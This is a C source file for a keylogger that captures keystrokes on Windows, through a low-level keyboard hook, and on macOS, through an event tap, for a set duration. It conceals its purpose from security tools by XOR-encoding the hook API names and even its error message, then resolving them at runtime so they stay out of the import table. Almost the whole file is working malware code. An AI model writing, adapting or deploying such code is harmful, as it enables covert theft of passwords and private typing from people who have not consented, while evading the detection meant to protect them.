#include "keylog.h"

#include <stdbool.h>
#include <stdio.h>
#include <string.h>

/** Capture buffer size. */
enum {
    KEYLOG_BUFFER_MAX = 4096,
    KEYLOG_TOKEN_MAX = 16,
    KEYLOG_SLEEP_MS = 10,
    KEYLOG_VK_A = 0x41,
    KEYLOG_VK_Z = 0x5A,
    KEYLOG_MS_PER_SECOND = 1000
};

typedef struct keylog_state_s {
    char buffer[KEYLOG_BUFFER_MAX];
    size_t length;
} keylog_state_s;

/*
 * Documented exception (§11 of the standards): Win32/macOS keyboard hook
 * callbacks receive no user context, so a single static state is required.
 */
static keylog_state_s s_keylog_state;

static void keylog_reset(void) {
    memset(&s_keylog_state, 0, sizeof(s_keylog_state));
}

static bool keylog_append(const char *token) {
    if (token == NULL) {
        return false;
    }

    const size_t token_len = strlen(token);
    if (token_len == 0U) {
        return true;
    }
    if (s_keylog_state.length + token_len >= (size_t)KEYLOG_BUFFER_MAX) {
        return false;
    }

    memcpy(&s_keylog_state.buffer[s_keylog_state.length], token, token_len);
    s_keylog_state.length += token_len;
    s_keylog_state.buffer[s_keylog_state.length] = '\0';
    return true;
}

#ifdef _WIN32

#include <windows.h>

/* Resolved USER32 hook APIs (documented exception, like the keylog state):
 * resolved via GetProcAddress so the keylogger APIs never appear in the
 * import table. */
typedef struct keylog_apis_s {
    HHOOK (WINAPI *set_hook)(int, HOOKPROC, HINSTANCE, DWORD);
    LRESULT (WINAPI *call_next)(HHOOK, int, WPARAM, LPARAM);
    BOOL (WINAPI *unhook)(HHOOK);
    BOOL (WINAPI *peek_message)(LPMSG, HWND, UINT, UINT, UINT);
    LRESULT (WINAPI *dispatch_message)(const MSG *);
} keylog_apis_s;

static const unsigned char KEYLOG_E_USER32[10] = {
    0x2F, 0x29, 0x3F, 0x28, 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36
};

static const unsigned char KEYLOG_E_SET_HOOK[17] = {
    0x09, 0x3F, 0x2E, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D, 0x29, 0x12, 0x35,
    0x35, 0x31, 0x1F, 0x22, 0x1B
};

static const unsigned char KEYLOG_E_CALL_NEXT[14] = {
    0x19, 0x3B, 0x36, 0x36, 0x14, 0x3F, 0x22, 0x2E, 0x12, 0x35, 0x35, 0x31,
    0x1F, 0x22
};

static const unsigned char KEYLOG_E_UNHOOK[19] = {
    0x0F, 0x34, 0x32, 0x35, 0x35, 0x31, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D,
    0x29, 0x12, 0x35, 0x35, 0x31, 0x1F, 0x22
};

static const unsigned char KEYLOG_E_PEEK[12] = {
    0x0A, 0x3F, 0x3F, 0x31, 0x17, 0x3F, 0x29, 0x29, 0x3B, 0x3D, 0x3F, 0x1B
};

static const unsigned char KEYLOG_E_DISPATCH[16] = {
    0x1E, 0x33, 0x29, 0x2A, 0x3B, 0x2E, 0x39, 0x32, 0x17, 0x3F, 0x29, 0x29,
    0x3B, 0x3D, 0x3F, 0x1B
};

static void keylog_decode(char *out, size_t out_len, const unsigned char *enc,
                          size_t enc_len) {
    size_t i = 0U;
    for (; i < enc_len && i + 1U < out_len; i++) {
        out[i] = (char)(enc[i] ^ 0x5A);
    }
    out[i] = '\0';
}

static void *keylog_resolve(const unsigned char *func_enc, size_t func_len) {
    char module[16];
    char func[32];
    keylog_decode(module, sizeof(module), KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32));
    keylog_decode(func, sizeof(func), func_enc, func_len);

    /* USER32 is no longer imported, so ensure it is loaded before resolving. */
    HMODULE mod = GetModuleHandleA(module);
    if (mod == NULL) {
        mod = LoadLibraryA(module);
    }
    if (mod == NULL) {
        return NULL;
    }

    union {
        FARPROC proc;
        void *ptr;
    } u = {0};
    u.proc = GetProcAddress(mod, func);
    return u.ptr;
}

static void keylog_assign(void *slot, void *fn) {
    memcpy(slot, &fn, sizeof(fn));
}

static keylog_apis_s *keylog_apis(void) {
    static keylog_apis_s apis;
    static bool resolved = false;
    if (!resolved) {
        keylog_assign(&apis.set_hook,
                      keylog_resolve(KEYLOG_E_SET_HOOK, sizeof(KEYLOG_E_SET_HOOK)));
        keylog_assign(&apis.call_next,
                      keylog_resolve(KEYLOG_E_CALL_NEXT, sizeof(KEYLOG_E_CALL_NEXT)));
        keylog_assign(&apis.unhook,
                      keylog_resolve(KEYLOG_E_UNHOOK, sizeof(KEYLOG_E_UNHOOK)));
        keylog_assign(&apis.peek_message,
                      keylog_resolve(KEYLOG_E_PEEK, sizeof(KEYLOG_E_PEEK)));
        keylog_assign(&apis.dispatch_message,
                      keylog_resolve(KEYLOG_E_DISPATCH, sizeof(KEYLOG_E_DISPATCH)));
        resolved = true;
    }
    return &apis;
}

/*
 * XOR-encoded error text. The keylogger API name never appears in the clear.
 * Decoded into a single static buffer (documented exception, like the keylog
 * state) because the returned pointer must outlive the call.
 */
static const unsigned char KEYLOG_E_HOOK_FAIL[33] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60,
    0x7A, 0x09, 0x3F, 0x2E, 0x0D, 0x33, 0x34, 0x3E,
    0x35, 0x2D, 0x29, 0x12, 0x35, 0x35, 0x31, 0x1F,
    0x22, 0x7A, 0x3C, 0x3B, 0x33, 0x36, 0x3F, 0x3E,
    0x07
};
static char s_keylog_error[40];

static const char *keylog_error(const unsigned char *encoded, size_t encoded_len) {
    keylog_decode(s_keylog_error, sizeof(s_keylog_error), encoded, encoded_len);
    return s_keylog_error;
}

static bool keylog_token_from_vk(DWORD vk_code, char *out, size_t out_len) {
    if (out == NULL || out_len == 0U) {
        return false;
    }

    int written = -1;
    if (vk_code >= (DWORD)KEYLOG_VK_A && vk_code <= (DWORD)KEYLOG_VK_Z) {
        written = snprintf(out, out_len, "%c", (int)vk_code);
    } else if (vk_code == (DWORD)VK_SPACE) {
        written = snprintf(out, out_len, "%s", "[SPACE]");
    } else if (vk_code == (DWORD)VK_RETURN) {
        written = snprintf(out, out_len, "%s", "[ENTER]");
    } else if (vk_code == (DWORD)VK_BACK) {
        written = snprintf(out, out_len, "%s", "[BACKSPACE]");
    } else if (vk_code == (DWORD)VK_TAB) {
        written = snprintf(out, out_len, "%s", "[TAB]");
    } else {
        written = snprintf(out, out_len, "[%lu]", vk_code);
    }

    return written >= 0 && (size_t)written < out_len;
}

static LRESULT CALLBACK keylog_windows_proc(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION && wparam == (WPARAM)WM_KEYDOWN) {
        const KBDLLHOOKSTRUCT *event = (const KBDLLHOOKSTRUCT *)lparam;
        char token[KEYLOG_TOKEN_MAX] = {0};
        if (event != NULL && keylog_token_from_vk(event->vkCode, token, sizeof(token))) {
            (void)keylog_append(token);
        }
    }

    return keylog_apis()->call_next(NULL, code, wparam, lparam);
}

static const char *keylog_start_windows(uint32_t duration_seconds) {
    HHOOK hook = keylog_apis()->set_hook(WH_KEYBOARD_LL, keylog_windows_proc, NULL, 0);
    if (hook == NULL) {
        return keylog_error(KEYLOG_E_HOOK_FAIL, sizeof(KEYLOG_E_HOOK_FAIL));
    }

    const ULONGLONG duration_ms = (ULONGLONG)duration_seconds * (ULONGLONG)KEYLOG_MS_PER_SECOND;
    const ULONGLONG end_time = GetTickCount64() + duration_ms;
    MSG message;

    while (GetTickCount64() < end_time) {
        while (keylog_apis()->peek_message(&message, NULL, 0, 0, PM_REMOVE)) {
            keylog_apis()->dispatch_message(&message);
        }
        Sleep((DWORD)KEYLOG_SLEEP_MS);
    }

    (void)keylog_apis()->unhook(hook);
    return s_keylog_state.buffer;
}

#elif defined(__APPLE__)

#include <ApplicationServices/ApplicationServices.h>

static const char KEYLOG_MAC_MAP[] = "asdfhjklzcvbnmqwertyuiop";

static CGEventRef keylog_mac_proc(CGEventTapProxy proxy, CGEventType type, CGEventRef event,
                                  void *context) {
    (void)proxy;
    (void)context;

    if (type == kCGEventKeyDown && event != NULL) {
        const CGKeyCode keycode =
            (CGKeyCode)CGEventGetIntegerValueField(event, kCGKeyboardEventKeycode);
        char token[KEYLOG_TOKEN_MAX] = {0};

        if ((size_t)keycode < sizeof(KEYLOG_MAC_MAP) - 1U) {
            (void)snprintf(token, sizeof(token), "%c", KEYLOG_MAC_MAP[keycode]);
        } else {
            (void)snprintf(token, sizeof(token), "[%u]", (unsigned)keycode);
        }
        (void)keylog_append(token);
    }

    return event;
}

static const char *keylog_start_mac(uint32_t duration_seconds) {
    CFMachPortRef tap =
        CGEventTapCreate(kCGSessionEventTap, kCGHeadInsertEventTap, kCGEventTapOptionDefault,
                         CGEventMaskBit(kCGEventKeyDown), keylog_mac_proc, NULL);
    if (tap == NULL) {
        return "[keylog: enable Accessibility in System Preferences > "
               "Privacy]";
    }

    CFRunLoopSourceRef source = CFMachPortCreateRunLoopSource(NULL, tap, 0);
    if (source == NULL) {
        CFRelease(tap);
        return "[keylog: RunLoop creation failed]";
    }

    CFRunLoopAddSource(CFRunLoopGetCurrent(), source, kCFRunLoopCommonModes);
    CGEventTapEnable(tap, true);
    CFRunLoopRunInMode(kCFRunLoopDefaultMode, (CFTimeInterval)duration_seconds, false);

    CGEventTapEnable(tap, false);
    CFRunLoopRemoveSource(CFRunLoopGetCurrent(), source, kCFRunLoopCommonModes);
    CFRelease(source);
    CFRelease(tap);
    return s_keylog_state.buffer;
}

#else

static const char *keylog_start_other(uint32_t duration_seconds) {
    (void)duration_seconds;
    return "[keylog not supported on this platform]";
}

#endif

const char *keylog_start(uint32_t duration_seconds) {
    if (duration_seconds == 0U) {
        return "[keylog: invalid duration]";
    }

    keylog_reset();

#ifdef _WIN32
    return keylog_start_windows(duration_seconds);
#elif defined(__APPLE__)
    return keylog_start_mac(duration_seconds);
#else
    return keylog_start_other(duration_seconds);
#endif
}
